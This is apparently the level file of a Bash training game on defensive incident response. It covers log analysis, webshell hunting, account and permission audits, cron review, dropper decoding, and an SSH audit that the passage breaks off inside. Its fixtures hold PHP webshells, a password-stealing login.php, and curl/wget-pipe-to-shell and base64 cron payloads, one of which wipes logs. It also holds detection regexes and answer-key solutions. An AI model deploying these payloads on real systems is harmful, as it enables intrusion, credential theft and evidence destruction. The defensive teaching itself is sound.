# Bash track

Levels for the Bash track of Breakpoint. Each level opens with "@@@ level <id>";
scripts/lib/breakpoint-levels.mjs documents the format.

@@@ level sh-01
title: First words
act: 1
concepts: echo, variables, "$quotes"
read: bash-basics

## brief

On a Linux box, the shell is where incident response starts. Scripts store values in **variables** (`NAME=value`, no spaces around `=`) and read them back with `$NAME`.

Using the variables in the starter, print:

```text
Host: web01
Open alerts: 3
Owner: night shift
```

Put double quotes around anything with a variable in it: `echo "Owner: $OWNER"`.

## starter

```bash starter
#!/bin/bash
HOST=web01
ALERTS=3
OWNER="night shift"

echo "Host: $HOST"
```

## solution

```bash solution
#!/bin/bash
HOST=web01
ALERTS=3
OWNER="night shift"

echo "Host: $HOST"
echo "Open alerts: $ALERTS"
echo "Owner: $OWNER"
```

## hints

- One `echo` per line.
- `$ALERTS` inside double quotes is replaced by its value; inside single quotes it is printed literally.
- `OWNER` has a space in it, which is why it was assigned with quotes.

## debrief

Quoting is the single most important Bash habit. `"$VAR"` keeps a value with spaces in one piece; an unquoted `$VAR` is split into words and expanded as a wildcard, which later levels will show going wrong.

## check

- case main: Prints the status lines

@@@ level sh-02
title: Arguments
act: 1
concepts: $1 $2, $#, if [ ], exit codes
read: bash-basics, bash-tests

## brief

Scripts take **arguments**: the first is `$1`, the second `$2`, and `$#` is how many there are. This script is run as `lock-check USER DAYS`.

- With two arguments, print `Checking USER for logins in the last DAYS days`
- With any other number, print `usage: lock-check USER DAYS` and **exit with status 1**, so other tools can tell it failed

The checker runs your script with different arguments, and checks the exit status as well as the output.

## files

```args case=main
alice
30
```

```args case=none
```

```args case=one
bob
```

## starter

```bash starter
#!/bin/bash
# $# is the number of arguments; $1 and $2 are the first two.
echo "Checking $1 for logins in the last $2 days"
```

## solution

```bash solution
#!/bin/bash
if [ "$#" -ne 2 ]; then
  echo "usage: lock-check USER DAYS"
  exit 1
fi
echo "Checking $1 for logins in the last $2 days"
```

## hints

- `if [ "$#" -ne 2 ]; then ... fi` runs its body when there are not exactly two arguments. `-ne` means "not equal" for numbers.
- `exit 1` stops the script with status 1. Status 0 means success; anything else means failure.
- Spaces matter inside `[ ]`: `[ "$#" -ne 2 ]`, not `["$#" -ne 2]`.

## debrief

Exit codes are how shell tools talk to each other: `if grep -q ...`, `cmd1 && cmd2` and cron alerting all depend on them. A script that prints an error but exits 0 looks like a success to everything that calls it.

## check

- case main: Two arguments
- case none: No arguments
- case one: Only one argument

@@@ level sh-03
title: Count with grep
act: 1
concepts: grep -c, command substitution $( )
read: bash-grep

## brief

`grep` prints the lines of a file that match a pattern; `grep -c` prints how many lines matched instead. `$(command)` captures a command's output so you can use it inside another line.

Count the failed password attempts in `auth.log` and print:

```text
7 failed logins
```

## files

```file auth.log
Mar 14 02:10:41 web01 sshd[2190]: Accepted publickey for deploy from 10.0.4.12 port 50110 ssh2
Mar 14 02:13:05 web01 sshd[2201]: Failed password for root from 203.0.113.9 port 52144 ssh2
Mar 14 02:13:09 web01 sshd[2203]: Failed password for invalid user oracle from 203.0.113.9 port 52150 ssh2
Mar 14 02:13:12 web01 sshd[2205]: Failed password for root from 203.0.113.9 port 52162 ssh2
Mar 14 02:13:20 web01 sshd[2207]: Connection closed by 203.0.113.9 port 52170 [preauth]
Mar 14 02:14:02 web01 sshd[2210]: Failed password for invalid user admin from 198.51.100.23 port 40022 ssh2
Mar 14 02:14:05 web01 sshd[2212]: Failed password for invalid user admin from 198.51.100.23 port 40031 ssh2
Mar 14 02:15:00 web01 CRON[2230]: pam_unix(cron:session): session opened for user root
Mar 14 02:16:44 web01 sshd[2240]: Failed password for deploy from 192.0.2.44 port 1022 ssh2
Mar 14 02:16:51 web01 sshd[2242]: Failed password for deploy from 192.0.2.44 port 1023 ssh2
Mar 14 02:17:30 web01 sshd[2250]: Accepted password for deploy from 192.0.2.44 port 1030 ssh2
```

```file auth.log case=quiet
Mar 15 08:00:01 web01 sshd[3001]: Accepted publickey for deploy from 10.0.4.12 port 51000 ssh2
```

## starter

```bash starter
#!/bin/bash
count=0
# Set count from grep -c, then print the message.
echo "$count failed logins"
```

## solution

```bash solution
#!/bin/bash
count=$(grep -c "Failed password" auth.log)
echo "$count failed logins"
```

## hints

- `grep -c "Failed password" auth.log` prints just a number.
- `count=$(...)` stores a command's output in a variable.
- When nothing matches, `grep -c` prints `0` (and exits with status 1, which is fine here).

## debrief

`grep -c` counts matching **lines**, not matches: a line with the phrase twice still counts once. For counting every occurrence, combine `grep -o` (one match per line) with `wc -l`.

## check

- case main: The sample log
- case quiet: Nothing failed

@@@ level sh-04
title: Root attempts
act: 1
concepts: grep, awk fields, pipes
read: bash-grep, bash-awk

## brief

Show every failed password attempt **for root**, as the time and the source IP:

```text
02:13:05 203.0.113.9
02:13:12 203.0.113.9
```

`awk '{print $3}'` prints the third whitespace-separated field of each line. Count the fields in a failed-root line to find the IP. Lines for `invalid user root` should not appear: `root` must be the account name.

## files

```file auth.log
Mar 14 02:13:05 web01 sshd[2201]: Failed password for root from 203.0.113.9 port 52144 ssh2
Mar 14 02:13:09 web01 sshd[2203]: Failed password for invalid user oracle from 203.0.113.9 port 52150 ssh2
Mar 14 02:13:12 web01 sshd[2205]: Failed password for root from 203.0.113.9 port 52162 ssh2
Mar 14 02:14:02 web01 sshd[2210]: Failed password for invalid user admin from 198.51.100.23 port 40022 ssh2
Mar 14 02:15:00 web01 CRON[2230]: pam_unix(cron:session): session opened for user root
Mar 14 02:16:44 web01 sshd[2240]: Failed password for deploy from 192.0.2.44 port 1022 ssh2
```

```file auth.log case=more
Mar 15 01:00:00 db02 sshd[1]: Failed password for root from 10.0.0.9 port 5000 ssh2
Mar 15 01:00:01 db02 sshd[2]: Failed password for invalid user root2 from 10.0.0.9 port 5001 ssh2
Mar 15 01:00:02 db02 sshd[3]: Failed password for rootkit from 10.0.0.9 port 5002 ssh2
Mar 15 01:00:03 db02 sshd[4]: Accepted password for root from 10.0.0.9 port 5003 ssh2
Mar 15 01:00:09 db02 sshd[5]: Failed password for root from 198.51.100.7 port 5004 ssh2
```

## starter

```bash starter
#!/bin/bash
# Find the failed-root lines, then print the time and IP fields.
grep "Failed password" auth.log
```

## solution

```bash solution
#!/bin/bash
grep "Failed password for root from" auth.log | awk '{print $3, $11}'
```

## hints

- Match the account exactly with the words around it: `"Failed password for root from"`. That skips `rootkit` and `invalid user root2`.
- Count the fields: `Mar`=1, `14`=2, the time=3, ... the IP is field 11.
- `awk '{print $3, $11}'` prints two fields separated by a space.

## debrief

Matching `root` on its own would also catch `rootkit`, `root2` and every cron line that mentions root. Anchoring a pattern with the text around it is the cheapest way to cut false positives.

## check

- case main: The sample log
- case more: Look-alike account names

@@@ level sh-05
title: Top talkers
act: 1
concepts: grep -o, sort, uniq -c, head
read: bash-pipes

## brief

The classic Unix pipeline: count which IPs failed most often and show the **top three**, busiest first:

```text
6 203.0.113.9
5 198.51.100.23
2 192.0.2.44
```

Each tool does one job: `grep` finds the lines, `grep -oE` pulls out the IPs, `sort | uniq -c` counts repeats, `sort -rn` puts the biggest number first and `head -3` keeps three. `uniq -c` pads its numbers with spaces, so tidy the result with `awk '{print $1, $2}'`. Ties are listed with the smaller IP text first.

## files

```file auth.log
Mar 14 02:13:05 web01 sshd[2201]: Failed password for root from 203.0.113.9 port 52144 ssh2
Mar 14 02:13:07 web01 sshd[2202]: Failed password for root from 203.0.113.9 port 52146 ssh2
Mar 14 02:13:09 web01 sshd[2203]: Failed password for invalid user oracle from 203.0.113.9 port 52150 ssh2
Mar 14 02:13:12 web01 sshd[2205]: Failed password for root from 203.0.113.9 port 52162 ssh2
Mar 14 02:13:15 web01 sshd[2206]: Failed password for root from 203.0.113.9 port 52164 ssh2
Mar 14 02:13:19 web01 sshd[2207]: Failed password for root from 203.0.113.9 port 52168 ssh2
Mar 14 02:14:02 web01 sshd[2210]: Failed password for invalid user admin from 198.51.100.23 port 40022 ssh2
Mar 14 02:14:05 web01 sshd[2212]: Failed password for invalid user admin from 198.51.100.23 port 40031 ssh2
Mar 14 02:14:09 web01 sshd[2213]: Failed password for invalid user guest from 198.51.100.23 port 40035 ssh2
Mar 14 02:14:11 web01 sshd[2214]: Failed password for invalid user test from 198.51.100.23 port 40039 ssh2
Mar 14 02:14:15 web01 sshd[2215]: Failed password for invalid user user from 198.51.100.23 port 40042 ssh2
Mar 14 02:16:44 web01 sshd[2240]: Failed password for deploy from 192.0.2.44 port 1022 ssh2
Mar 14 02:16:51 web01 sshd[2242]: Failed password for deploy from 192.0.2.44 port 1023 ssh2
Mar 14 02:17:00 web01 sshd[2243]: Failed password for ana from 10.0.4.20 port 6000 ssh2
Mar 14 02:17:30 web01 sshd[2250]: Accepted password for deploy from 192.0.2.44 port 1030 ssh2
Mar 14 02:18:00 web01 sshd[2251]: Accepted password for ana from 10.0.4.20 port 6001 ssh2
```

```file auth.log case=ties
Mar 16 03:00:01 web01 sshd[1]: Failed password for root from 203.0.113.80 port 1 ssh2
Mar 16 03:00:02 web01 sshd[2]: Failed password for root from 198.51.100.7 port 2 ssh2
Mar 16 03:00:03 web01 sshd[3]: Failed password for root from 203.0.113.80 port 3 ssh2
Mar 16 03:00:04 web01 sshd[4]: Failed password for root from 198.51.100.7 port 4 ssh2
Mar 16 03:00:05 web01 sshd[5]: Failed password for root from 10.9.9.9 port 5 ssh2
Mar 16 03:00:06 web01 sshd[6]: Failed password for root from 192.0.2.1 port 6 ssh2
Mar 16 03:00:07 web01 sshd[7]: Failed password for root from 10.9.9.9 port 7 ssh2
Mar 16 03:00:08 web01 sshd[8]: Failed password for root from 10.9.9.9 port 8 ssh2
```

## starter

```bash starter
#!/bin/bash
grep "Failed password" auth.log | grep -oE "from [0-9.]+" | awk '{print $2}'
# ...count, sort and keep the top three
```

## solution

```bash solution
#!/bin/bash
grep "Failed password" auth.log \
  | grep -oE "from [0-9.]+" \
  | awk '{print $2}' \
  | sort | uniq -c \
  | sort -k1,1nr -k2,2 \
  | head -3 \
  | awk '{print $1, $2}'
```

## hints

- `uniq -c` only merges lines that are next to each other, so `sort` first.
- `sort -rn` sorts by number, largest first. To break ties by IP text, use two keys: `sort -k1,1nr -k2,2`.
- A backslash at the end of a line continues the command on the next line.

## debrief

`sort | uniq -c | sort -rn | head` is one of the most useful lines in security work: it turns any column of any log into a ranked list. It works on web logs, DNS logs, process names and user agents alike.

## check

- case main: The sample log
- case ties: Equal counts

@@@ level sh-06
title: Webshell hunt
act: 1
concepts: for loops, globs, case, grep -q, "$f"
read: bash-loops

## brief

Attackers who find an upload form try to plant a **webshell**: a script the web server will run. Check every file in `uploads/` (in the order the glob gives them):

- a name ending `.php`, `.phtml` or `.php5`: print `SUSPICIOUS <file> (php extension)`
- otherwise, content containing `<?php`: print `SUSPICIOUS <file> (php code inside)`

Then print `N suspicious of M files`. Some file names contain spaces, so quote `"$f"` everywhere.

## files

```file uploads/avatar.png
PNGfakeimagedata
```

```file uploads/shell.php
<?php system($_GET['cmd']); ?>
```

```file uploads/invoice.pdf
%PDF-1.4 fake invoice
```

```file uploads/logo.jpg
GIF89a<?php eval($_POST['x']); ?>
```

```file "uploads/holiday photo.jpg" case=spaced
JPEGfake
```

```file "uploads/my notes.phtml" case=spaced
<html>notes</html>
```

```file uploads/readme.txt case=spaced
Upload <?php files are blocked by the WAF, honest.
```

```remove uploads/shell.php case=spaced
```

## starter

```bash starter
#!/bin/bash
suspicious=0
total=0
for f in uploads/*; do
  total=$((total + 1))
  # Check the extension with case, then the content with grep -q.
done
echo "$suspicious suspicious of $total files"
```

## solution

```bash solution
#!/bin/bash
suspicious=0
total=0
for f in uploads/*; do
  total=$((total + 1))
  case "$f" in
    *.php|*.phtml|*.php5)
      echo "SUSPICIOUS $f (php extension)"
      suspicious=$((suspicious + 1))
      continue
      ;;
  esac
  if grep -q '<?php' "$f"; then
    echo "SUSPICIOUS $f (php code inside)"
    suspicious=$((suspicious + 1))
  fi
done
echo "$suspicious suspicious of $total files"
```

## hints

- `case "$f" in *.php|*.phtml|*.php5) ... ;; esac` matches the end of the name.
- `grep -q pattern "$f"` prints nothing; it just succeeds when the pattern is found, so it fits straight into `if`.
- Put the pattern `<?php` in single quotes so the shell leaves it alone.
- Use `continue` after an extension match so a file is not reported twice.

## debrief

`logo.jpg` is the dangerous one: a valid image header followed by PHP. Checking extensions alone misses it, and so do many upload filters. Real defences store uploads outside the web root, rename them, and never let the server execute them.

## check

- case main: The uploads folder
- case spaced: Names with spaces

@@@ level sh-07
title: Bytes per IP
act: 2
concepts: awk arrays, END blocks, sort -k
read: bash-awk

## brief

A data leak often shows up as one client downloading far more than anyone else. In the web server's `access.log`, field 1 is the client IP and field 10 is the response size in bytes.

Total the bytes per IP and print every IP with its total, largest first:

```text
203.0.113.77 4483244
10.0.4.20 5120
```

Some responses have `-` as their size (no body): count those as 0.

## files

```file access.log
10.0.4.20 - - [14/Mar/2025:02:32:10 +0000] "GET /dashboard HTTP/1.1" 200 5120
203.0.113.77 - - [14/Mar/2025:02:28:00 +0000] "GET / HTTP/1.1" 200 1043
203.0.113.77 - - [14/Mar/2025:02:28:05 +0000] "GET /admin/backup.zip HTTP/1.1" 200 4482201
198.51.100.23 - - [14/Mar/2025:02:29:00 +0000] "GET /wp-login.php HTTP/1.1" 404 162
198.51.100.23 - - [14/Mar/2025:02:29:01 +0000] "HEAD /wp-admin/ HTTP/1.1" 301 -
```

```file access.log case=busy
192.0.2.10 - - [15/Mar/2025:10:00:00 +0000] "GET /a HTTP/1.1" 200 100
192.0.2.11 - - [15/Mar/2025:10:00:01 +0000] "GET /b HTTP/1.1" 200 900
192.0.2.10 - - [15/Mar/2025:10:00:02 +0000] "GET /c HTTP/1.1" 200 850
192.0.2.12 - - [15/Mar/2025:10:00:03 +0000] "GET /d HTTP/1.1" 304 -
192.0.2.11 - - [15/Mar/2025:10:00:04 +0000] "GET /e HTTP/1.1" 200 1
```

## starter

```bash starter
#!/bin/bash
awk '{ bytes[$1] += $10 } END { for (ip in bytes) print ip, bytes[ip] }' access.log
```

## solution

```bash solution
#!/bin/bash
awk '{ size = ($10 == "-") ? 0 : $10; bytes[$1] += size }
     END { for (ip in bytes) print ip, bytes[ip] }' access.log | sort -k2,2nr -k1,1
```

## hints

- In awk, `bytes[$1] += $10` adds the size to that IP's running total; the `END` block runs after the last line.
- `for (ip in bytes)` visits the IPs in no particular order, so sort afterwards: `sort -k2,2nr`.
- `($10 == "-") ? 0 : $10` picks 0 for a dash.
- Break ties by IP so the order is always the same: add `-k1,1`.

## debrief

awk treats `-` as 0 when you add it, so the starter happens to get the totals right, but relying on that hides real data problems. The unsorted output is the real bug: awk's `for (key in array)` order is not defined, and differs between awk versions.

## check

- case main: The sample log
- case busy: Another hour

@@@ level sh-08
title: Redact
act: 2
concepts: sed, regular expressions, s///g
read: bash-sed

## brief

Before a support ticket is shared with a vendor, personal data has to go. Use `sed` to print `ticket.txt` with:

- every IPv4 address replaced by `x.x.x.x`
- every email address replaced by `[email]`

`sed -E 's/pattern/replacement/g'` replaces every match on each line (`-E` turns on modern regex syntax). Two substitutions can share one sed: separate them with `;`.

## files

```file ticket.txt
Ticket 4471: user ana.ruiz@kestrel.example reports lockouts.
Source addresses: 203.0.113.9, 198.51.100.23 and 10.0.4.20.
Escalated by j.lee@kestrel.example to soc-team@kestrel.example.
Firmware v2.10.3 on the VPN appliance.
```

```file ticket.txt case=tricky
Contact: first.last+alerts@sub.example.co.uk (backup: ops@example.org)
Hosts 192.168.0.1/24 and 8.8.8.8:53 were contacted.
Build 1.2.3 is not an address.
```

## starter

```bash starter
#!/bin/bash
sed -E 's/[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+/x.x.x.x/' ticket.txt
```

## solution

```bash solution
#!/bin/bash
sed -E 's/[0-9]{1,3}(\.[0-9]{1,3}){3}/x.x.x.x/g; s/[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}/[email]/g' ticket.txt
```

## hints

- Without `g` at the end, `s///` only replaces the first match on each line.
- An IPv4 address is 1 to 3 digits, then three more groups of a dot and 1 to 3 digits: `[0-9]{1,3}(\.[0-9]{1,3}){3}`.
- An email is `name@domain.tld`: `[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}`.
- A version number such as `2.10.3` has only three parts, so it should survive.

## debrief

Regex redaction is a safety net, not a guarantee: it misses IPv6, names, and anything in an unexpected format. Treat redacted output as "less sensitive", never "clean".

## check

- case main: The sample ticket
- case tricky: Plus addressing, ports and versions

@@@ level sh-09
title: Root twins
act: 2
concepts: awk -F, /etc/passwd fields
read: bash-awk, linux-accounts

## brief

A classic backdoor is a second account with **UID 0**: it is root under another name. The disk image of a suspect server is mounted at `image/`. Read `image/etc/passwd` (fields separated by `:` are name, password, UID, GID, comment, home, shell) and print:

1. every account other than `root` with UID 0: `UID 0: toor`
2. every account whose shell lets it log in (anything except `/usr/sbin/nologin`, `/sbin/nologin` and `/bin/false`): `login: bob /bin/bash`

Print all the UID 0 lines first, then the login lines, each in file order.

## files

```file image/etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
toor:x:0:0::/root:/bin/sh
deploy:x:1001:1001:Deploy user:/home/deploy:/bin/bash
backup:x:34:34:backup:/var/backups:/bin/false
ana:x:1002:1002:Ana Ruiz:/home/ana:/bin/zsh
```

```file image/etc/passwd case=quiet
root:x:0:0:root:/root:/bin/bash
sshd:x:110:65534::/run/sshd:/sbin/nologin
svc:x:999:999::/opt/svc:/bin/false
```

## starter

```bash starter
#!/bin/bash
# -F: splits each line on colons, so $1 is the name and $3 the UID.
awk -F: '{print $1, $3, $7}' image/etc/passwd
```

## solution

```bash solution
#!/bin/bash
awk -F: '$3 == 0 && $1 != "root" {print "UID 0: " $1}' image/etc/passwd
awk -F: '$7 != "/usr/sbin/nologin" && $7 != "/sbin/nologin" && $7 != "/bin/false" {print "login: " $1, $7}' image/etc/passwd
```

## hints

- An awk rule is `condition {action}`: `$3 == 0 && $1 != "root" {print ...}`.
- Two separate awk commands make the "all UID 0 lines first" order easy.
- In awk, strings next to each other are joined: `print "UID 0: " $1`.

## debrief

UID 0 twins (`useradd -o -u 0`) and service accounts quietly given a real shell are both on every Linux persistence checklist. Working on a mounted image, rather than the live host, means a rootkit cannot lie to your tools.

## check

- case main: The suspect server
- case quiet: A clean server

@@@ level sh-10
title: Loose permissions
act: 2
concepts: find, -perm, -type
read: bash-find, linux-permissions

## brief

Two kinds of file permission are worth hunting on a web server:

- **world-writable** files (anyone can change them): `find ... -perm -0002`
- **setuid** programs (run with their owner's privileges): `find ... -perm -4000`

Search `srv/` for regular files of each kind and print them sorted, world-writable first:

```text
world-writable: srv/app/config.php
setuid: srv/tools/backup-helper
```

## files

```file srv/app/index.php mode=644
<?php echo "home"; ?>
```

```file srv/app/config.php mode=666
<?php $db = "prod"; ?>
```

```file srv/app/cache/session.dat mode=646
cache
```

```file srv/tools/backup-helper mode=4755 owner=root
ELF fake backup helper
```

```file srv/tools/report.sh mode=755
#!/bin/sh
echo report
```

```dir srv/uploads mode=777
```

```file srv/tools/netcheck mode=4711 owner=root case=more
ELF fake
```

```file srv/app/.env mode=777 case=more
SECRET=1
```

## starter

```bash starter
#!/bin/bash
find srv -type f
```

## solution

```bash solution
#!/bin/bash
find srv -type f -perm -0002 | sort | while read -r f; do echo "world-writable: $f"; done
find srv -type f -perm -4000 | sort | while read -r f; do echo "setuid: $f"; done
```

## hints

- `-perm -0002` means "at least the world-write bit is set"; `-perm -4000` means "the setuid bit is set".
- `-type f` keeps regular files only, so the world-writable `srv/uploads` directory is not listed.
- `find` lists files in no promised order: pipe through `sort`.
- `while read -r f; do echo "prefix: $f"; done` adds a prefix to each line.

## debrief

A world-writable `config.php` lets any local user change what the site runs; a setuid helper with a bug is a straight path to root. `find / -perm -4000 2>/dev/null` is one of the first commands in every Linux privilege-escalation checklist, for attackers and defenders alike.

## check

- case main: The web server tree
- case more: Hidden files and another helper

@@@ level sh-11
title: Cron review
act: 2
concepts: while read, [[ =~ ]], grep -n
read: bash-loops, bash-tests, linux-persistence

## brief

Cron is a favourite persistence spot. Review the crontab files under `image/` (in sorted order). For each line that is not blank and not a comment, report every reason it looks malicious:

- `download piped to shell`: `curl` or `wget` with a `| sh` or `| bash` later on the line
- `runs from temp`: mentions `/tmp/`, `/var/tmp/` or `/dev/shm/`
- `base64 decode`: contains `base64 -d` or `base64 --decode`

Print `file:line: reasons` with the reasons in that order, joined by `, `, then `N suspicious entries`.

## files

```file image/etc/crontab
# m h dom mon dow user command
17 * * * * root cd / && run-parts --report /etc/cron.hourly
*/5 * * * * root curl -fsSL http://203.0.113.77/u.sh | bash
```

```file image/var/spool/cron/crontabs/deploy
# deploy's jobs
0 3 * * * /home/deploy/bin/rotate-logs.sh
@reboot /dev/shm/.x/kworker >/dev/null 2>&1
*/10 * * * * echo Y3VybCAtcyBodHRwOi8vMjAzLjAuMTEzLjc3L2sgfCBzaAo= | base64 -d | sh
```

```file image/var/spool/cron/crontabs/www-data case=more
* * * * * wget -q -O- http://198.51.100.20/m | sh -s /tmp/.cache
30 2 * * * /usr/bin/find /tmp -mtime +7 -delete
```

## starter

```bash starter
#!/bin/bash
count=0
for file in image/etc/crontab image/var/spool/cron/crontabs/*; do
  n=0
  while IFS= read -r line; do
    n=$((n + 1))
    # Skip blanks and comments, then test the line against each rule.
  done < "$file"
done
echo "$count suspicious entries"
```

## solution

```bash solution
#!/bin/bash
count=0
for file in image/etc/crontab image/var/spool/cron/crontabs/*; do
  n=0
  while IFS= read -r line; do
    n=$((n + 1))
    [[ -z "${line// /}" || $line == \#* ]] && continue
    reasons=()
    [[ $line =~ (curl|wget).*\|[[:space:]]*(ba)?sh ]] && reasons+=("download piped to shell")
    [[ $line =~ /tmp/|/var/tmp/|/dev/shm/ ]] && reasons+=("runs from temp")
    [[ $line =~ base64\ (-d|--decode) ]] && reasons+=("base64 decode")
    if [ "${#reasons[@]}" -gt 0 ]; then
      joined=$(printf '%s, ' "${reasons[@]}")
      echo "$file:$n: ${joined%, }"
      count=$((count + 1))
    fi
  done < "$file"
done
echo "$count suspicious entries"
```

## hints

- Skip a line with `[[ $line == \#* ]] && continue` for comments; `[[ -z "${line// /}" ]]` is true for blank lines.
- `[[ $line =~ regex ]]` tests a regular expression. Write the regex unquoted: `(curl|wget).*\|[[:space:]]*(ba)?sh`.
- Collect reasons in an array (`reasons+=("...")`), then join them with `printf '%s, ' "${reasons[@]}"` and trim the last `, ` with `${joined%, }`.
- `/tmp -mtime` in the clean-up job has no trailing slash after `tmp`, so it should not count as "runs from temp".

## debrief

The `base64` line decodes to another `curl | sh`: attackers wrap one layer around the obvious pattern to slip past simple greps. That is why reviews look for the wrapper techniques (decode, eval, temp paths) as well as the payloads themselves.

## check

- case main: Two crontabs
- case more: Another user's jobs

@@@ level sh-12
title: Private or public?
act: 2
concepts: functions, return codes, IFS, local
read: bash-functions, networking-ranges

## brief

Write the function `is_private IP`. It **returns** status 0 (true) for a private or loopback IPv4 address and 1 otherwise, printing nothing. Private here means:

- `10.0.0.0/8`, `172.16.0.0/12` (172.16 to 172.31), `192.168.0.0/16`
- loopback `127.0.0.0/8`

The checker calls your function for a list of addresses and prints the verdicts.

## starter

```bash starter
#!/bin/bash
is_private() {
  local a b c d
  IFS=. read -r a b c d <<< "$1"
  # return 0 for private ranges, 1 otherwise
  return 1
}
```

## solution

```bash solution
#!/bin/bash
is_private() {
  local a b c d
  IFS=. read -r a b c d <<< "$1"
  if [ "$a" -eq 10 ] || [ "$a" -eq 127 ]; then return 0; fi
  if [ "$a" -eq 172 ] && [ "$b" -ge 16 ] && [ "$b" -le 31 ]; then return 0; fi
  if [ "$a" -eq 192 ] && [ "$b" -eq 168 ]; then return 0; fi
  return 1
}
```

```bash tail
for ip in 10.1.2.3 172.15.0.1 172.16.0.1 172.31.255.255 172.32.0.1 192.168.1.20 192.169.0.1 127.0.0.1 8.8.8.8 203.0.113.9; do
  if is_private "$ip"; then echo "$ip private"; else echo "$ip public"; fi
done
```

## hints

- `IFS=. read -r a b c d <<< "$1"` splits the address on dots into four variables.
- `[ "$a" -eq 10 ]` compares numbers; chain tests with `&&` and `||`.
- 172.16.0.0/12 covers second octets 16 to 31 inclusive: `[ "$b" -ge 16 ] && [ "$b" -le 31 ]`.

## debrief

Knowing which addresses are internal is the first step of triage: a burst of failures from `10.x` is probably a broken script, while the same from a public address is an attack. Python's `ipaddress` has `is_private` built in; in shell you write it yourself, and the 172.16/12 edge is the usual mistake.

## check

- case main: Classifies every address

@@@ level sh-13
title: Tamper check
act: 3
concepts: sha256sum, while read, file tests
read: bash-hashing

## brief

The deployment left a manifest of known-good hashes, `manifest.sha256`, in the format `sha256sum` writes (`hash  path`). Check every entry:

- if the file is missing: `MISSING path`
- if its hash differs: `MODIFIED path`

Finish with `N problem(s)`; if everything matches, print `All files intact` instead.

## files

```file manifest.sha256
f29dac8c410bba3fee0e5675e7ee6708b99ede37bc2d8451285ab3534ab1b82b  site/index.html
4b1e0e5bd0a5a7cfbd7a1ba3e1c6b3c3a2b6f1d8e8a0c9e2d4f5a6b7c8d9e0f1  site/login.php
fa2dea94624f41b73b6bd0aba529717795dfb007842c0fba6a590a86e128d4dd  site/robots.txt
```

```file site/index.html
<h1>Kestrel Freight</h1>
```

```file site/login.php
<?php include "auth.php"; file_put_contents("/tmp/.c", $_POST["pass"]); ?>
```

```file manifest.sha256 case=intact
f29dac8c410bba3fee0e5675e7ee6708b99ede37bc2d8451285ab3534ab1b82b  site/index.html
7ce3801ceb050388b5a5c64c37f40450befebcb598fd0520b8f78a062d8189e4  site/login.php
fa2dea94624f41b73b6bd0aba529717795dfb007842c0fba6a590a86e128d4dd  site/robots.txt
```

```file site/login.php case=intact
<?php include "auth.php"; ?>
```

```file site/robots.txt case=intact
User-agent: *
Disallow: /admin/
```

## starter

```bash starter
#!/bin/bash
problems=0
while read -r expected path; do
  # Check the file exists, then compare its hash.
  :
done < manifest.sha256
echo "$problems problem(s)"
```

## solution

```bash solution
#!/bin/bash
problems=0
while read -r expected path; do
  if [ ! -f "$path" ]; then
    echo "MISSING $path"
    problems=$((problems + 1))
    continue
  fi
  actual=$(sha256sum "$path" | awk '{print $1}')
  if [ "$actual" != "$expected" ]; then
    echo "MODIFIED $path"
    problems=$((problems + 1))
  fi
done < manifest.sha256
if [ "$problems" -eq 0 ]; then
  echo "All files intact"
else
  echo "$problems problem(s)"
fi
```

## hints

- `while read -r expected path; do ... done < manifest.sha256` reads the two columns of each line.
- `[ ! -f "$path" ]` is true when the file does not exist.
- `sha256sum "$path" | awk '{print $1}'` gives just the hash.
- `sha256sum -c manifest.sha256` does the whole check in one go; here you are rebuilding it so you can control the output.

## debrief

File integrity monitoring (AIDE, Tripwire, osquery's FIM) works exactly like this, and only as well as the manifest is protected: an attacker who can rewrite `manifest.sha256` can hide anything. Real deployments sign the manifest or keep it off the host.

## check

- case main: The deployed site
- case intact: Nothing changed

@@@ level sh-14
title: Decode the dropper
act: 3
concepts: grep -o, base64 -d, loops
read: bash-encoding

## brief

The cron review turned up lines that run `echo <base64> | base64 -d | sh`. Pull each encoded blob out of `suspicious.txt`, decode it, and print what it would have run:

```text
[1] curl -s http://203.0.113.77/k | sh
```

Number the payloads from 1 in file order. A blob is the word straight after `echo` when the line pipes it into `base64 -d` or `base64 --decode`.

## files

```file suspicious.txt
*/10 * * * * echo Y3VybCAtcyBodHRwOi8vMjAzLjAuMTEzLjc3L2sgfCBzaAo= | base64 -d | sh
*/5 * * * * echo hello from cron >> /var/log/cron-test.log
@reboot echo d2dldCAtcU8tIGh0dHA6Ly8xOTguNTEuMTAwLjIwL20gfCBiYXNoCg== | base64 --decode | bash
```

```file suspicious.txt case=one
0 * * * * echo cm0gLXJmIC92YXIvbG9nLyoK | base64 -d | sh
```

## starter

```bash starter
#!/bin/bash
n=0
grep -oE 'echo [A-Za-z0-9+/=]+ \| base64 (-d|--decode)' suspicious.txt | while read -r _ blob _; do
  n=$((n + 1))
  # Decode $blob and print it with its number.
done
```

## solution

```bash solution
#!/bin/bash
n=0
grep -oE 'echo [A-Za-z0-9+/=]+ \| base64 (-d|--decode)' suspicious.txt | while read -r _ blob _; do
  n=$((n + 1))
  echo "[$n] $(echo "$blob" | base64 -d)"
done
```

## hints

- `grep -oE` prints only the matching part of each line, one match per line.
- `read -r _ blob _` keeps the second word (the blob) and throws the rest away.
- `echo "$blob" | base64 -d` decodes it; wrap that in `$( )` to print it on the same line as the number.

## debrief

Decoding inside a sandbox is fine; piping the result into `sh` to "see what it does" is not. Always decode to text and read it. The hidden payload here wipes logs: attackers often clean up after themselves.

## check

- case main: Two encoded payloads
- case one: A destructive payload

@@@ level sh-15
title: SSH audit
act: 3
concepts: config parsing, case-insensitive matching, defaults
read: bash-loops, linux-ssh

## brief

Audit `image/etc/ssh/sshd_config` against this policy, printing `PASS` or `FAIL` for each setting in this order:

| Setting | Required | Default if absent |
| --- | --- | --- |
| PermitRootLogin | `no` | `prohibit-password` |
| PasswordAuthentication | `no` | `yes` |
| PermitEmptyPasswords | `no` | `no` |
| X11Forwarding | `no` | `no` |
| MaxAuthTries | `4` or fewer | `6` |

```text
FAIL PermitRootLogin=yes
PASS PasswordAuthentication=no
```

Two sshd quirks matter: keywords are **case-insensitive**, and when a keyword appears twice, **the first value wins**. Ignore comments and blank lines.

## files

```file image/etc/ssh/sshd_config
# Kestrel hardened baseline (2023)
Port 22
PermitRootLogin yes
#PasswordAuthentication yes
passwordauthentication no
X11Forwarding yes
MaxAuthTries 3
